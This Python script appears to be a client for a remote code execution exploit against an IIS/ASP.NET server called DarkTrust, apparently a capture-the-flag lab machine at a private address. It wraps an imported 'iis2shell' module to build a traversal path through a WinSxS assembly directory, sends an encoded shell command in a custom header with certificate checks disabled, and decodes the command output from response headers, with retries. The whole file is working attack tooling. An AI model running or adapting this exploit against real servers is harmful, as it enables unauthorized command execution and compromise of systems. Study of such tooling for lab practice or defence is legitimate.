#!/usr/bin/env python3
"""Run commands on DarkTrust through iis2shell, with explicit SNI and Host header."""
import argparse
import http.client
import ssl
import sys
import time
from pathlib import Path

BASE = Path(__file__).resolve().parent
TOOLS = BASE if (BASE / "iis2shell.py").exists() else BASE / "tools" / "iis2shell"
sys.path.insert(0, str(TOOLS))
import iis2shell  # noqa: E402

DEFAULT_WINSXS = "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15912.0_none_f151494915932ca3"


class SNIHTTPSConnection(http.client.HTTPSConnection):
    def __init__(self, host, port, *, sni=None, **kwargs):
        super().__init__(host, port, **kwargs)
        self.sni = sni

    def connect(self):
        http.client.HTTPConnection.connect(self)
        self.sock = self._context.wrap_socket(
            self.sock, server_hostname=self.sni or self.host
        )


class DarkTrustClient:
    def __init__(self, ip, port, sni, host_header, timeout):
        self.ip = ip
        self.port = port
        self.sni = sni
        self.host_header = host_header
        self.timeout = timeout

    def get(self, path, cmd):
        conn = SNIHTTPSConnection(
            self.ip,
            self.port,
            sni=self.sni,
            timeout=self.timeout,
            context=ssl._create_unverified_context(),
        )
        try:
            conn.request(
                "GET",
                path,
                headers={
                    "Host": self.host_header,
                    "X-C0": iis2shell.encode_cmd(cmd),
                    "Connection": "close",
                },
            )
            resp = conn.getresponse()
            body = resp.read()
            return resp.status, {k.lower(): v for k, v in resp.getheaders()}, body
        finally:
            conn.close()


def run_with_retries(client, winsxs, cmd, nonce, dots, retries=3):
    last = None
    for attempt in range(1, retries + 1):
        try:
            path = iis2shell.exploit_path(winsxs, nonce, dots, "")
            status, headers, body = client.get(path, cmd)
            if "x-x" in headers:
                out = iis2shell.decode_out(headers.get("x-o", ""))
                dropped = headers.get("x-d", "0")
                if dropped.isdigit() and int(dropped) > 0:
                    out += "\n[output truncated, %s base64 characters dropped]" % dropped
                return out, headers.get("x-x"), status, body, None
            last = (status, body)
        except Exception as exc:  # noqa: BLE001
            last = ("EXC", repr(exc).encode())
        if attempt < retries:
            time.sleep(1)
    return None, None, last[0], last[1], last


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--ip", default="10.129.207.80")
    ap.add_argument("--port", type=int, default=443)
    ap.add_argument("--sni", default="DarkTrust")
    ap.add_argument("--host-header", default="DarkTrust")
    ap.add_argument("--winsxs", default=DEFAULT_WINSXS)
    ap.add_argument("--cmd", required=True)
    ap.add_argument("--timeout", type=int, default=120)
    ap.add_argument("--dots-extra", type=int, default=0)
    ap.add_argument("--retries", type=int, default=3)
    ap.add_argument("-v", "--verbose", action="store_true")
    args = ap.parse_args()

    client = DarkTrustClient(
        args.ip, args.port, args.sni, args.host_header, args.timeout
    )
    nonce = "k%d" % int(time.time() * 1000000)
    dots = max(iis2shell.DOTS, 2 + len(iis2shell.head_segments(iis2shell.vb_lines("x"))) + 3) + args.dots_extra
    out, code, status, body, err = run_with_retries(
        client, args.winsxs, args.cmd, nonce, dots, args.retries
    )
    if out is None:
        print(f"[!] No exploit output (HTTP {status})", file=sys.stderr)
        if args.verbose and body:
            title = __import__("re").search(rb"<title>([^<]*)", body)
            print("[-] title:", title.group(1).decode(errors="replace") if title else body[:200])
            print("[-] err:", err)
        return 1
    sys.stdout.write(out)
    if out and not out.endswith("\n"):
        print()
    if args.verbose:
        print(f"[status={status} exit={code}]", file=sys.stderr)
    return 0 if code == "0" else 2


if __name__ == "__main__":
    raise SystemExit(main())
